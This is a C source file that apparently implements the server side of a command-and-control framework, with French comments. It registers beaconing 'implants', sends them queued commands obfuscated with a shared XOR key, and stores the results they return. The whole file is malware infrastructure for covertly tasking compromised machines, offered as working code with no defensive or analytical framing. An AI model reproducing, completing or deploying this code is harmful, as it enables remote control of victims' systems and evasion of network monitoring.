#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include "../include/utils.h"
#include "../include/session.h"
#include "../../common/include/xor.h" // clé et fonction XOR partagées
#include "../../common/include/xor.h"

int handle_beacon(int client_socket, const char *agent_id) {
    pthread_mutex_lock(&agents_mutex);
    int idx = register_agent(agent_id);
    if (idx < 0) {
        pthread_mutex_unlock(&agents_mutex);
        // chiffre "NONE" avant envoi
        uint8_t enc[8] = {0};
        xor_transform((uint8_t *)"NONE", enc, 4, (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        send(client_socket, enc, 4, 0);
        return -1;
    }
    if (agents[idx].has_task) {
        // chiffre la commande avant envoi à l'implant
        size_t task_len = strlen(agents[idx].task);
        uint8_t enc_task[512] = {0};
        xor_transform((uint8_t *)agents[idx].task, enc_task, task_len, (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        send(client_socket, enc_task, task_len, 0);
        memset(agents[idx].task, 0, sizeof(agents[idx].task));
        agents[idx].has_task = 0;
        printf("[*] Commande envoyée à l'agent %s\n", agent_id);
    } else {
        // chiffre "NONE" avant envoi
        uint8_t enc2[8] = {0};
        xor_transform((uint8_t *)"NONE", enc2, 4, (uint8_t *)XOR_KEY, XOR_KEY_LEN);
        send(client_socket, enc2, 4, 0);
    }
    pthread_mutex_unlock(&agents_mutex);
    return 0;
}

int handle_result(int client_socket, const char *agent_id, const char *result) {
    pthread_mutex_lock(&agents_mutex);
    int idx = find_agent(agent_id);
    if (idx < 0) {
        pthread_mutex_unlock(&agents_mutex);
        send(client_socket, "UNKNOWN", 7, 0);
        return -1;
    }
    strncpy(agents[idx].result, result, sizeof(agents[idx].result) - 1);
    agents[idx].has_result = 1;
    pthread_mutex_unlock(&agents_mutex);
    return 0;
}